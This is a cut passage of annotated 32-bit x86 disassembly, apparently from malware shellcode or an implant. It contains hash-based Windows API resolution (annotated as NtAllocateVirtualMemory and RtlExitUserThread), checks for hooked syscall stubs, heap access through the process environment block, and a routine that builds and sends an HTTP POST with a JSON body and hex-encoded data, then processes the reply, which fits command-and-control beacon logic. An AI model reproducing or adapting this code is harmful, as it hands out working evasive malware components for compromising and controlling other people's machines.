    movzx ebx, byte ptr [edx - 0x20]
.L86d:
    je short .L874
.L86f:
    cmp bl, 0xe9
.L872:
    jne short .L888
.L874:
    add ecx, 1
.L877:
    cmp byte ptr [edx - 0x21], 0xcc
.L87b:
    jne short .L860
.L87d:
    xor edx, edx
.L87f:
    mov eax, edx
.L881:
    pop ebx
.L882:
    ret
.L883:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L887:
    nop
.L888:
    xor edx, edx
.L88a:
    cmp bl, 0xb8
.L88d:
    jne short .L87f
.L88f:
    cmp byte ptr [eax + 5], 0xe8
.L893:
    jne short .L87f
.L895:
    cmp byte ptr [eax + 6], 3
.L899:
    jne short .L87f
.L89b:
    cmp byte ptr [eax + 0xd], 0x8b
.L89f:
    jne short .L87f
.L8a1:
    cmp byte ptr [eax + 0xe], 0xd4
.L8a5:
    jne short .L87f
.L8a7:
    movzx edx, byte ptr [eax + 2]
.L8ab:
    mov ebx, edx
.L8ad:
    movzx edx, byte ptr [eax + 1]
.L8b1:
    shl ebx, 8
.L8b4:
    or edx, ebx
.L8b6:
    add edx, ecx
.L8b8:
    jmp short .L87f
.L8ba:
    nop
.L8bb:
    nop
.L8bc:
    nop
.L8bd:
    nop
.L8be:
    nop
.L8bf:
    nop
/* custom 32-bit API-name hash (case-sensitive export name) */
.L8c0:
    push ebx
.L8c1:
    mov ebx, dword ptr [esp + 8]
.L8c5:
    movsx edx, byte ptr [ebx]
.L8c8:
    test dl, dl
.L8ca:
    je short .L910
.L8cc:
    mov ecx, 0x10
.L8d1:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L8d8:
    lea eax, [edx + ecx]
.L8db:
    add ebx, 1
.L8de:
    mov edx, eax
.L8e0:
    shr edx, 8
.L8e3:
    add eax, edx
.L8e5:
    movsx edx, byte ptr [ebx]
.L8e8:
    mov ecx, eax
.L8ea:
    shl ecx, 7
.L8ed:
    xor ecx, eax
.L8ef:
    test dl, dl
.L8f1:
    jne short .L8d8
.L8f3:
    mov eax, ecx
.L8f5:
    pop ebx
.L8f6:
    xor eax, 9
.L8f9:
    add ecx, eax
.L8fb:
    mov eax, ecx
.L8fd:
    shl eax, 0xd
.L900:
    xor eax, ecx
.L902:
    mov ecx, eax
.L904:
    shr ecx, 0x13
.L907:
    add eax, ecx
.L909:
    ret
.L90a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L910:
    mov eax, 0x52029
.L915:
    pop ebx
.L916:
    ret
.L917:
    nop
.L918:
    nop
.L919:
    nop
.L91a:
    nop
.L91b:
    nop
.L91c:
    nop
.L91d:
    nop
.L91e:
    nop
.L91f:
    nop
.L920:
    push esi
.L921:
    push ebx
.L922:
    mov ebx, dword ptr [esp + 0xc]
.L926:
    test ebx, ebx
.L928:
    je short .L980
.L92a:
    mov eax, ebx
.L92c:
    call .L25c0
.L931:
    lea esi, [eax + eax]
.L934:
    add esi, ebx
.L936:
    mov ecx, 0x10
.L93b:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L93f:
    nop
.L940:
    movzx eax, byte ptr [ebx]
.L943:
    cmp al, 0x60
.L945:
    lea edx, [eax - 0x20]
.L948:
    cmova eax, edx
.L94b:
    add ebx, 1
.L94e:
    movzx edx, al
.L951:
    lea eax, [edx + ecx]
.L954:
    mov edx, eax
.L956:
    shr edx, 8
.L959:
    add eax, edx
.L95b:
    mov ecx, eax
.L95d:
    shl ecx, 7
.L960:
    xor ecx, eax
.L962:
    cmp ebx, esi
.L964:
    jne short .L940
.L966:
    mov eax, ecx
.L968:
    pop ebx
.L969:
    pop esi
.L96a:
    xor eax, 9
.L96d:
    add eax, ecx
.L96f:
    mov ecx, eax
.L971:
    shl ecx, 0xd
.L974:
    xor eax, ecx
.L976:
    mov ecx, eax
.L978:
    shr ecx, 0x13
.L97b:
    add eax, ecx
.L97d:
    ret
.L97e:
    .byte 0x66,0x90   /* nop */
.L980:
    xor esi, esi
.L982:
    jmp short .L934
.L984:
    nop
.L985:
    nop
.L986:
    nop
.L987:
    nop
.L988:
    nop
.L989:
    nop
.L98a:
    nop
.L98b:
    nop
.L98c:
    nop
.L98d:
    nop
.L98e:
    nop
.L98f:
    nop
.L990:
    push esi
.L991:
    push ebx
.L992:
    mov edx, dword ptr [esp + 0x10]
.L996:
    movzx eax, byte ptr [esp + 0xc]
.L99b:
    movsx ebx, dl
.L99e:
    mov ecx, ebx
.L9a0:
    mov esi, eax
.L9a2:
    neg ecx
.L9a4:
    shl esi, cl
.L9a6:
    mov ecx, ebx
.L9a8:
    pop ebx
.L9a9:
    sar eax, cl
.L9ab:
    test dl, dl
.L9ad:
    cmovle eax, esi
.L9b0:
    pop esi
.L9b1:
    ret
.L9b2:
    nop
.L9b3:
    nop
.L9b4:
    nop
.L9b5:
    nop
.L9b6:
    nop
.L9b7:
    nop
.L9b8:
    nop
.L9b9:
    nop
.L9ba:
    nop
.L9bb:
    nop
.L9bc:
    nop
.L9bd:
    nop
.L9be:
    nop
.L9bf:
    nop
.L9c0:
    push ebp
.L9c1:
    mov ecx, 0x7d22
.L9c6:
    push edi
.L9c7:
    push esi
.L9c8:
    push ebx
.L9c9:
    sub esp, 0x7c
.L9cc:
    lea edx, [esp + 0x63]
.L9d0:
    mov ebx, dword ptr [esp + 0x90]
.L9d7:
    mov word ptr [esp + 0x41], cx
.L9dc:
    lea ebp, [esp + 0x41]
.L9e0:
    mov dword ptr [esp], edx
.L9e3:
    mov dword ptr [esp + 0x57], 0x54534f50   /* literal "POST" */
.L9eb:
    mov byte ptr [esp + 0x5b], 0
.L9f0:
    mov dword ptr [esp + 0x63], 0x2233227b   /* literal "{"3"" */
.L9f8:
    mov dword ptr [esp + 0x67], 0x222c303a   /* literal ":0,"" */
.La00:
    mov dword ptr [esp + 0x6b], 0x223a2230   /* literal "0":"" */
.La08:
    mov byte ptr [esp + 0x6f], 0
.La0d:
    mov byte ptr [esp + 0x43], 0
.La12:
    mov dword ptr [esp + 0x44], 0
.La1a:
    mov dword ptr [esp + 0x48], 0
.La22:
    mov dword ptr [esp + 0x4c], 0x1100
.La2a:
    call .L24f0
.La2f:
    mov esi, eax
.La31:
    mov eax, dword ptr [ebx + 0x60]
.La34:
    mov dword ptr [esp], eax
.La37:
    call .L24f0
.La3c:
    mov dword ptr [esp], ebp
.La3f:
    add esi, eax
.La41:
    call .L24f0
.La46:
    add esi, eax
.La48:
    lea edi, [esi + 1]
.La4b:
    mov eax, dword ptr fs:[0x18]
.La51:
    mov dword ptr [esp + 8], edi
.La55:
    mov dword ptr [esp + 4], 8
.La5d:
    mov eax, dword ptr [eax + 0x30]
.La60:
    mov eax, dword ptr [eax + 0x18]
.La63:
    mov dword ptr [esp], eax
.La66:
    call dword ptr [ebx + 0x90]
.La6c:
    sub esp, 0xc
.La6f:
    lea edx, [esp + 0x63]
.La73:
    mov dword ptr [esp], eax
.La76:
    mov dword ptr [esp + 4], edx
.La7a:
    mov dword ptr [esp + 0x28], eax
.La7e:
    call .L2450
.La83:
    mov eax, dword ptr [ebx + 0x60]
.La86:
    mov dword ptr [esp + 4], eax
.La8a:
    mov eax, dword ptr [esp + 0x28]
.La8e:
    mov dword ptr [esp], eax
.La91:
    call .L2450
.La96:
    mov dword ptr [esp + 4], ebp
.La9a:
    mov ebp, dword ptr [esp + 0x28]
.La9e:
    mov dword ptr [esp], ebp
.Laa1:
    call .L2450
.Laa6:
    mov eax, dword ptr fs:[0x18]
.Laac:
    mov dword ptr [esp + 8], edi
.Lab0:
    mov dword ptr [esp + 4], 8
.Lab8:
    mov eax, dword ptr [eax + 0x30]
.Labb:
    mov eax, dword ptr [eax + 0x18]
.Labe:
    mov dword ptr [esp], eax
.Lac1:
    call dword ptr [ebx + 0x90]
.Lac7:
    sub esp, 0xc
.Laca:
    mov ecx, eax
.Lacc:
    mov dword ptr [esp + 0x2c], eax
.Lad0:
    mov dword ptr [esp + 0x10], 8
.Lad8:
    mov eax, dword ptr [ebx + 0x68]
.Ladb:
    mov dword ptr [esp + 8], esi
.Ladf:
    mov dword ptr [esp + 0xc], eax
.Lae3:
    mov dword ptr [esp + 4], ecx
.Lae7:
    mov dword ptr [esp], ebp
.Laea:
    call .L40
.Laef:
    mov eax, dword ptr [ebx + 0x5c]
.Laf2:
    test eax, eax
.Laf4:
    je .L10e8
.Lafa:
    cmp eax, 1
.Lafd:
    je .L1188
.Lb03:
    cmp eax, 2
.Lb06:
    je .L1110
.Lb0c:
    mov eax, dword ptr [esp + 0x48]
.Lb10:
    mov dword ptr [esp], eax
.Lb13:
    call .L24f0
.Lb18:
    mov esi, eax
.Lb1a:
    mov eax, dword ptr [ebx + 0x3c]
.Lb1d:
    mov dword ptr [esp], eax
.Lb20:
    call .L24f0
.Lb25:
    add esi, eax
.Lb27:
    mov eax, dword ptr [ebx + 0x40]
.Lb2a:
    mov dword ptr [esp], eax
.Lb2d:
    call .L24f0
.Lb32:
    mov edx, eax
.Lb34:
    lea edx, [esi + edx + 1]
.Lb38:
    mov eax, dword ptr fs:[0x18]
.Lb3e:
    mov dword ptr [esp + 8], edx
.Lb42:
    mov dword ptr [esp + 4], 8
.Lb4a:
    mov eax, dword ptr [eax + 0x30]
.Lb4d:
    mov eax, dword ptr [eax + 0x18]
.Lb50:
    mov dword ptr [esp], eax
.Lb53:
    call dword ptr [ebx + 0x90]
.Lb59:
    sub esp, 0xc
.Lb5c:
    mov edi, eax
.Lb5e:
    mov dword ptr [esp + 0x30], eax
.Lb62:
    mov eax, dword ptr [ebx + 0x3c]
.Lb65:
    mov dword ptr [esp], edi
.Lb68:
    mov dword ptr [esp + 4], eax
.Lb6c:
    call .L2450
.Lb71:
    mov eax, dword ptr [esp + 0x48]
.Lb75:
    mov dword ptr [esp], edi
.Lb78:
    mov dword ptr [esp + 4], eax
.Lb7c:
    call .L2450
.Lb81:
    mov eax, dword ptr [ebx + 0x40]
.Lb84:
    mov dword ptr [esp], edi
.Lb87:
    mov dword ptr [esp + 4], eax
.Lb8b:
    call .L2450
.Lb90:
    mov edx, dword ptr [ebx + 0x30]
.Lb93:
    cmp edx, 1
.Lb96:
    sbb eax, eax
.Lb98:
    not eax
.Lb9a:
    and eax, 3
.Lb9d:
    cmp dword ptr [ebx + 0x58], 1
.Lba1:
    mov dword ptr [esp + 0x10], 0
.Lba9:
    mov dword ptr [esp + 0xc], 0
.Lbb1:
    sbb esi, esi
.Lbb3:
    mov dword ptr [esp + 8], edx
.Lbb7:
    and esi, 0xff800000
.Lbbd:
    mov dword ptr [esp + 4], eax
.Lbc1:
    mov eax, dword ptr [ebx + 0x64]
.Lbc4:
    sub esi, 0x7b37fd00
.Lbca:
    mov dword ptr [esp], eax
.Lbcd:
    call dword ptr [ebx + 0xe8]
.Lbd3:
    sub esp, 0x14
.Lbd6:
    mov ecx, eax
.Lbd8:
    mov dword ptr [esp + 0x34], eax
.Lbdc:
    test eax, eax
.Lbde:
    je .L103c
.Lbe4:
    mov dword ptr [esp + 0x1c], 0
.Lbec:
    mov dword ptr [esp + 0x18], 0
.Lbf4:
    mov dword ptr [esp + 0x14], 3
.Lbfc:
    mov dword ptr [esp + 0x10], 0
.Lc04:
    mov dword ptr [esp + 0xc], 0
.Lc0c:
    movzx eax, word ptr [ebx + 0x54]
.Lc10:
    mov dword ptr [esp + 8], eax
.Lc14:
    mov eax, dword ptr [ebx]
.Lc16:
    mov dword ptr [esp], ecx
.Lc19:
    mov dword ptr [esp + 4], eax
.Lc1d:
    call dword ptr [ebx + 0xec]
.Lc23:
    sub esp, 0x20
.Lc26:
    mov ecx, eax
.Lc28:
    mov dword ptr [esp + 0x38], eax
.Lc2c:
    test eax, eax
.Lc2e:
    je .L102c
.Lc34:
    mov dword ptr [esp + 0x1c], 0
.Lc3c:
    mov dword ptr [esp + 0x18], esi
.Lc40:
    mov dword ptr [esp + 0x14], 0
.Lc48:
    mov dword ptr [esp + 0x10], 0
.Lc50:
    mov dword ptr [esp + 0xc], 0
.Lc58:
    mov eax, dword ptr [ebx + 4]
.Lc5b:
    mov dword ptr [esp], ecx
.Lc5e:
    mov dword ptr [esp + 8], eax
.Lc62:
    lea eax, [esp + 0x57]
.Lc66:
    mov dword ptr [esp + 4], eax
.Lc6a:
    call dword ptr [ebx + 0xf0]
.Lc70:
    sub esp, 0x20
.Lc73:
    mov ebp, eax
.Lc75:
    test eax, eax
.Lc77:
    je .L101c
.Lc7d:
    mov eax, dword ptr [ebx + 0x34]
.Lc80:
    mov esi, dword ptr [ebx + 0xf4]
.Lc86:
    test eax, eax
.Lc88:
    je short .Lcec
.Lc8a:
    mov edx, dword ptr [ebx + 0x38]
.Lc8d:
    test edx, edx
.Lc8f:
    je short .Lcec
.Lc91:
    mov dword ptr [esp], eax
.Lc94:
    call .L24f0
.Lc99:
    add eax, 1
.Lc9c:
    mov dword ptr [esp + 0xc], eax
.Lca0:
    mov eax, dword ptr [ebx + 0x34]
.Lca3:
    mov dword ptr [esp + 4], 0x2b
.Lcab:
    mov dword ptr [esp + 8], eax
.Lcaf:
    mov dword ptr [esp], ebp
.Lcb2:
    call esi
.Lcb4:
    mov eax, dword ptr [ebx + 0x38]
.Lcb7:
    mov esi, dword ptr [ebx + 0xf4]
.Lcbd:
    sub esp, 0x10
.Lcc0:
    mov dword ptr [esp], eax
.Lcc3:
    call .L24f0
.Lcc8:
    add eax, 1
.Lccb:
    mov dword ptr [esp + 0xc], eax
.Lccf:
    mov eax, dword ptr [ebx + 0x38]
.Lcd2:
    mov dword ptr [esp + 4], 0x2c
.Lcda:
    mov dword ptr [esp + 8], eax
.Lcde:
    mov dword ptr [esp], ebp
.Lce1:
    call esi
.Lce3:
    mov esi, dword ptr [ebx + 0xf4]
.Lce9:
    sub esp, 0x10
.Lcec:
    lea eax, [esp + 0x4c]
.Lcf0:
    mov dword ptr [esp + 0xc], 4
.Lcf8:
    mov dword ptr [esp + 8], eax
.Lcfc:
    mov dword ptr [esp + 4], 0x1f
.Ld04:
    mov dword ptr [esp], ebp
.Ld07:
    call esi
.Ld09:
    mov eax, dword ptr [ebx + 0x50]
.Ld0c:
    xor esi, esi
.Ld0e:
    sub esp, 0x10
.Ld11:
    test eax, eax
.Ld13:
    jle short .Ld44
.Ld15:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.Ld18:
    mov dword ptr [esp + 0xc], 0x20000000
.Ld20:
    mov dword ptr [esp + 8], 0xffffffff
.Ld28:
    mov eax, dword ptr [ebx + esi*4 + 8]
.Ld2c:
    add esi, 1
.Ld2f:
    mov dword ptr [esp], ebp
.Ld32:
    mov dword ptr [esp + 4], eax
.Ld36:
    call dword ptr [ebx + 0xf8]
.Ld3c:
    sub esp, 0x10
.Ld3f:
    cmp dword ptr [ebx + 0x50], esi
.Ld42:
    jg short .Ld18
.Ld44:
    mov edi, dword ptr [esp + 0x30]
.Ld48:
    mov esi, dword ptr [ebx + 0xfc]
.Ld4e:
    mov dword ptr [esp], edi
.Ld51:
    call .L24f0
.Ld56:
    mov dword ptr [esp + 0xc], edi
.Ld5a:
    mov dword ptr [esp + 0x10], eax
.Ld5e:
    mov dword ptr [esp + 8], 0
.Ld66:
    mov dword ptr [esp + 4], 0
.Ld6e:
    mov dword ptr [esp], ebp
.Ld71:
    call esi
.Ld73:
    sub esp, 0x14
.Ld76:
    test eax, eax
.Ld78:
    je .L1010
.Ld7e:
    xor esi, esi
.Ld80:
    jmp short .Ldfe
.Ld82:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.Ld88:
    add eax, 1
.Ld8b:
    mov ecx, dword ptr fs:[0x18]
.Ld92:
    mov dword ptr [esp + 0xc], eax
.Ld96:
    mov dword ptr [esp + 8], edx
.Ld9a:
    mov dword ptr [esp + 4], 8
.Lda2:
    mov eax, dword ptr [ecx + 0x30]
.Lda5:
    mov eax, dword ptr [eax + 0x18]
.Lda8:
    mov dword ptr [esp], eax
.Ldab:
    call dword ptr [ebx + 0x94]
.Ldb1:
    sub esp, 0x10
.Ldb4:
    mov dword ptr [esp + 0x44], eax
.Ldb8:
    mov edx, dword ptr [esp + 0x5c]
.Ldbc:
    add eax, esi
.Ldbe:
    mov dword ptr [esp + 4], edi
.Ldc2:
    mov dword ptr [esp], eax
.Ldc5:
    mov dword ptr [esp + 8], edx
.Ldc9:
    call .L2410
.Ldce:
    mov eax, dword ptr fs:[0x18]
.Ldd4:
    mov dword ptr [esp + 8], edi
.Ldd8:
    mov dword ptr [esp + 4], 0
.Lde0:
    mov eax, dword ptr [eax + 0x30]
.Lde3:
    mov eax, dword ptr [eax + 0x18]
.Lde6:
    mov dword ptr [esp], eax
.Lde9:
    call dword ptr [ebx + 0x98]
.Ldef:
    sub esp, 0xc
.Ldf2:
    mov eax, dword ptr [esp + 0x44]
.Ldf6:
    add esi, dword ptr [esp + 0x5c]
.Ldfa:
    mov byte ptr [eax + esi], 0
.Ldfe:
    lea eax, [esp + 0x50]
.Le02:
    mov dword ptr [esp + 0x50], 0
.Le0a:
    mov dword ptr [esp + 0xc], 0
.Le12:
    mov dword ptr [esp + 8], 0
.Le1a:
    mov dword ptr [esp + 4], eax
.Le1e:
    mov dword ptr [esp], ebp
.Le21:
    call dword ptr [ebx + 0x100]
.Le27:
    sub esp, 0x10
.Le2a:
    test eax, eax
.Le2c:
    je .Lefc
.Le32:
    mov eax, dword ptr [esp + 0x50]
.Le36:
    test eax, eax
.Le38:
    je .Lefc
.Le3e:
    add eax, 1
.Le41:
    mov edx, dword ptr fs:[0x18]
.Le48:
    mov dword ptr [esp + 8], eax
.Le4c:
    mov dword ptr [esp + 4], 8
.Le54:
    mov eax, dword ptr [edx + 0x30]
.Le57:
    mov eax, dword ptr [eax + 0x18]
.Le5a:
    mov dword ptr [esp], eax
.Le5d:
    call dword ptr [ebx + 0x90]
.Le63:
    sub esp, 0xc
.Le66:
    mov edi, eax
.Le68:
    lea eax, [esp + 0x5c]
.Le6c:
    mov dword ptr [esp + 4], edi
.Le70:
    mov dword ptr [esp + 0xc], eax
.Le74:
    mov eax, dword ptr [esp + 0x50]
.Le78:
    mov dword ptr [esp], ebp
.Le7b:
    mov dword ptr [esp + 8], eax
.Le7f:
    call dword ptr [ebx + 0x104]
.Le85:
    sub esp, 0x10
.Le88:
    test eax, eax
.Le8a:
    je short .Led8
.Le8c:
    mov eax, dword ptr [esp + 0x5c]
.Le90:
    test eax, eax
.Le92:
    je short .Led8
.Le94:
    mov edx, dword ptr [esp + 0x44]
.Le98:
    add eax, esi
.Le9a:
    test edx, edx
.Le9c:
    jne .Ld88
.Lea2:
    add eax, 2
.Lea5:
    mov edx, dword ptr fs:[0x18]
.Leac:
    mov dword ptr [esp + 8], eax
.Leb0:
    mov dword ptr [esp + 4], 8
.Leb8:
    mov eax, dword ptr [edx + 0x30]
.Lebb:
    mov eax, dword ptr [eax + 0x18]
.Lebe:
    mov dword ptr [esp], eax
.Lec1:
    call dword ptr [ebx + 0x90]
.Lec7:
    sub esp, 0xc
.Leca:
    mov dword ptr [esp + 0x44], eax
.Lece:
    jmp .Ldb8
.Led3:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.Led7:
    nop
.Led8:
    mov eax, dword ptr fs:[0x18]
.Lede:
    mov dword ptr [esp + 8], edi
.Lee2:
    mov dword ptr [esp + 4], 0
.Leea:
    mov eax, dword ptr [eax + 0x30]
.Leed:
    mov eax, dword ptr [eax + 0x18]
.Lef0:
    mov dword ptr [esp], eax
.Lef3:
    call dword ptr [ebx + 0x98]
.Lef9:
    sub esp, 0xc
.Lefc:
    mov eax, dword ptr [ebx + 0x44]
.Leff:
    mov edx, dword ptr [ebx + 0x48]
.Lf02:
    mov ecx, dword ptr [esp + 0x44]
.Lf06:
    test eax, eax
.Lf08:
    jne short .Lf12
.Lf0a:
    test edx, edx
.Lf0c:
    je .L11ad
.Lf12:
    mov dword ptr [esp + 8], ecx
.Lf16:
    mov dword ptr [esp + 4], edx
.Lf1a:
    mov dword ptr [esp], eax
.Lf1d:
    call .L2b0
.Lf22:
    mov edi, eax
.Lf24:
    test eax, eax
.Lf26:
    je .Lfe3
.Lf2c:
    mov dword ptr [esp], eax
.Lf2f:
    call .L24f0
.Lf34:
    mov esi, eax
.Lf36:
    lea edx, [esi + 1]
.Lf39:
    mov eax, dword ptr fs:[0x18]
.Lf3f:
    mov dword ptr [esp + 8], edx
.Lf43:
    mov dword ptr [esp + 4], 8
.Lf4b:
    mov eax, dword ptr [eax + 0x30]
.Lf4e:
    mov eax, dword ptr [eax + 0x18]
.Lf51:
    mov dword ptr [esp], eax
.Lf54:
    call dword ptr [ebx + 0x90]
.Lf5a:
    sub esp, 0xc
.Lf5d:
    mov dword ptr [esp + 8], esi
.Lf61:
    mov dword ptr [esp + 4], edi
.Lf65:
    mov dword ptr [esp], eax
.Lf68:
    mov dword ptr [esp + 0x3c], eax
.Lf6c:
    call .L2410
.Lf71:
    mov ecx, dword ptr [esp + 0x44]
.Lf75:
    mov eax, dword ptr fs:[0x18]
.Lf7b:
    mov dword ptr [esp + 8], ecx
.Lf7f:
    mov dword ptr [esp + 4], 0
.Lf87:
    mov eax, dword ptr [eax + 0x30]
.Lf8a:
    mov eax, dword ptr [eax + 0x18]
.Lf8d:
    mov dword ptr [esp], eax
.Lf90:
    call dword ptr [ebx + 0x98]
.Lf96:
    sub esp, 0xc
.Lf99:
    mov edx, dword ptr [esp + 0x3c]
.Lf9d:
    lea eax, [esp + 0x44]
.Lfa1:
    mov dword ptr [esp], ebx
.Lfa4:
    mov dword ptr [esp + 8], eax
.Lfa8:
    mov dword ptr [esp + 4], edx
.Lfac:
    mov dword ptr [esp + 0x44], 0
.Lfb4:
    call .L2070
.Lfb9:
    mov edx, dword ptr [esp + 0x3c]
.Lfbd:
    mov esi, eax
.Lfbf:
    mov eax, dword ptr fs:[0x18]
.Lfc5:
    mov dword ptr [esp + 8], edx
.Lfc9:
    mov dword ptr [esp + 4], 0
.Lfd1:
    mov eax, dword ptr [eax + 0x30]
.Lfd4:
    mov eax, dword ptr [eax + 0x18]
.Lfd7:
    mov dword ptr [esp], eax
.Lfda:
    call dword ptr [ebx + 0x98]
.Lfe0:
    sub esp, 0xc
.Lfe3:
    mov eax, dword ptr [esp + 0x44]
.Lfe7:
    mov dword ptr [esp + 0x10], 8
.Lfef:
    mov edx, dword ptr [ebx + 0x68]
.Lff2:
    mov dword ptr [esp + 4], eax
.Lff6:
    mov dword ptr [esp], eax
.Lff9:
    mov dword ptr [esp + 0xc], edx
.Lffd:
    mov dword ptr [esp + 8], esi
.L1001:
    call .L40
.L1006:
    mov eax, dword ptr [esp + 0x44]
.L100a:
    mov dword ptr [ebx + 0x70], esi
.L100d:
    mov dword ptr [ebx + 0x6c], eax
.L1010:
    mov dword ptr [esp], ebp
.L1013:
    call dword ptr [ebx + 0x108]
.L1019:
    sub esp, 4
.L101c:
    mov eax, dword ptr [esp + 0x38]
.L1020:
    mov dword ptr [esp], eax
.L1023:
    call dword ptr [ebx + 0x108]
.L1029:
    sub esp, 4
.L102c:
    mov eax, dword ptr [esp + 0x34]
.L1030:
    mov dword ptr [esp], eax
.L1033:
    call dword ptr [ebx + 0x108]
.L1039:
    sub esp, 4
.L103c:
    mov edx, dword ptr [esp + 0x48]
.L1040:
    mov eax, dword ptr fs:[0x18]
.L1046:
    mov dword ptr [esp + 8], edx
.L104a:
    mov dword ptr [esp + 4], 0
.L1052:
    mov eax, dword ptr [eax + 0x30]
.L1055:
    mov eax, dword ptr [eax + 0x18]
.L1058:
    mov dword ptr [esp], eax
.L105b:
    call dword ptr [ebx + 0x98]
.L1061:
    sub esp, 0xc
.L1064:
    mov ecx, dword ptr [esp + 0x30]
.L1068:
    mov eax, dword ptr fs:[0x18]
.L106e:
    mov dword ptr [esp + 8], ecx
.L1072:
    mov dword ptr [esp + 4], 0
.L107a:
    mov eax, dword ptr [eax + 0x30]
.L107d:
    mov eax, dword ptr [eax + 0x18]
.L1080:
    mov dword ptr [esp], eax
.L1083:
    call dword ptr [ebx + 0x98]
.L1089:
    sub esp, 0xc
.L108c:
    mov ecx, dword ptr [esp + 0x28]
.L1090:
    mov eax, dword ptr fs:[0x18]
.L1096:
    mov dword ptr [esp + 8], ecx
.L109a:
    mov dword ptr [esp + 4], 0
.L10a2:
    mov eax, dword ptr [eax + 0x30]
.L10a5:
    mov eax, dword ptr [eax + 0x18]
.L10a8:
    mov dword ptr [esp], eax
.L10ab:
    call dword ptr [ebx + 0x98]
.L10b1:
    sub esp, 0xc
.L10b4:
    mov ecx, dword ptr [esp + 0x2c]
.L10b8:
    mov eax, dword ptr fs:[0x18]
.L10be:
    mov dword ptr [esp + 8], ecx
.L10c2:
    mov dword ptr [esp + 4], 0
.L10ca:
    mov eax, dword ptr [eax + 0x30]
.L10cd:
    mov eax, dword ptr [eax + 0x18]
.L10d0:
    mov dword ptr [esp], eax
.L10d3:
    call dword ptr [ebx + 0x98]
.L10d9:
    sub esp, 0xc
.L10dc:
    add esp, 0x7c
.L10df:
    pop ebx
.L10e0:
    pop esi
.L10e1:
    pop edi
.L10e2:
    pop ebp
.L10e3:
    ret
.L10e4:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L10e8:
    lea eax, [esp + 0x48]
.L10ec:
    mov dword ptr [esp + 8], esi
.L10f0:
    mov dword ptr [esp + 0xc], eax
.L10f4:
    mov eax, dword ptr [esp + 0x2c]
.L10f8:
    mov dword ptr [esp], ebx
.L10fb:
    mov dword ptr [esp + 4], eax
.L10ff:
    call .L2320
.L1104:
    mov eax, dword ptr [esp + 0x48]
.L1108:
    jmp .Lb10
.L110d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1110:
    add edi, edi
.L1112:
    mov eax, dword ptr fs:[0x18]
.L1118:
    mov dword ptr [esp + 8], edi
.L111c:
    mov dword ptr [esp + 4], 8
.L1124:
    mov eax, dword ptr [eax + 0x30]
.L1127:
    mov eax, dword ptr [eax + 0x18]
.L112a:
    mov dword ptr [esp], eax
.L112d:
    call dword ptr [ebx + 0x90]
.L1133:
    sub esp, 0xc
.L1136:
    mov dword ptr [esp + 0x48], eax
.L113a:
    mov dword ptr [esp + 0x5c], 0x78323025   /* literal "%02x" */
.L1142:
    mov byte ptr [esp + 0x60], 0
.L1147:
    test esi, esi
.L1149:
    je .Lb10
.L114f:
    xor ebp, ebp
.L1151:
    lea edi, [esp + 0x5c]
.L1155:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L1158:
    mov ecx, dword ptr [esp + 0x2c]
.L115c:
    lea eax, [eax + ebp*2]
.L115f:
    movzx ecx, byte ptr [ecx + ebp]
.L1163:
    add ebp, 1
.L1166:
    mov dword ptr [esp + 4], edi
.L116a:
    mov dword ptr [esp], eax
.L116d:
    mov dword ptr [esp + 8], ecx
.L1171:
    call dword ptr [ebx + 0x88]
.L1177:
    mov eax, dword ptr [esp + 0x48]
.L117b:
    cmp ebp, esi
.L117d:
    jne short .L1158
.L117f:
    jmp .Lb10
.L1184:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L1188:
    lea eax, [esp + 0x48]
.L118c:
    mov dword ptr [esp + 8], esi
.L1190:
    mov dword ptr [esp + 0xc], eax
.L1194:
    mov eax, dword ptr [esp + 0x2c]
.L1198:
    mov dword ptr [esp], ebx
.L119b:
    mov dword ptr [esp + 4], eax
.L119f:
    call .L2180
.L11a4:
    mov eax, dword ptr [esp + 0x48]
.L11a8:
    jmp .Lb10
.L11ad:
    lea eax, [esp + 0x5c]
.L11b1:
    mov dword ptr [esp + 4], ecx
.L11b5:
    mov dword ptr [esp + 8], eax
.L11b9:
    mov dword ptr [esp], ebx
.L11bc:
    mov dword ptr [esp + 0x5c], 0
.L11c4:
    call .L2070
.L11c9:
    mov edx, dword ptr [esp + 0x44]
.L11cd:
    mov esi, eax
.L11cf:
    mov eax, dword ptr fs:[0x18]
.L11d5:
    mov dword ptr [esp + 8], edx
.L11d9:
    mov dword ptr [esp + 4], 0
.L11e1:
    mov eax, dword ptr [eax + 0x30]
.L11e4:
    mov eax, dword ptr [eax + 0x18]
.L11e7:
    mov dword ptr [esp], eax
.L11ea:
    call dword ptr [ebx + 0x98]
.L11f0:
    sub esp, 0xc
.L11f3:
    mov eax, dword ptr [esp + 0x5c]
.L11f7:
    mov dword ptr [esp + 0x44], eax
.L11fb:
    jmp .Lfe7
.L1200:
    push ebp
.L1201:
    mov edx, 0x6977
.L1206:
    mov ecx, 0x7263
.L120b:
    mov ebp, 0x2e32
.L1210:
    push edi
.L1211:
    push esi
.L1212:
    push ebx
.L1213:
    mov ebx, 0x2e74
.L1218:
    sub esp, 0x7c
.L121b:
    mov eax, dword ptr [esp + 0x104]
.L1222:
    mov dword ptr [esp + 4], 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L122a:
    mov word ptr [esp + 0x58], dx
.L122f:
    mov esi, dword ptr [esp + 0x1a8]
.L1236:
    mov dword ptr [esp + 8], eax
.L123a:
    lea eax, [esp + 0x90]
.L1241:
    mov edi, dword ptr [esp + 0x1a4]
.L1248:
    mov dword ptr [esp], eax
.L124b:
    mov word ptr [esp + 0x64], cx
.L1250:
    call .L410
.L1255:
    mov dword ptr [esp + 4], 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L125d:
    mov dword ptr [esp + 0x11c], eax
.L1264:
    mov eax, 0x696e
.L1269:
    mov word ptr [esp + 0x5a], ax
.L126e:
    mov eax, 0x7079
.L1273:
    mov word ptr [esp + 0x66], ax
.L1278:
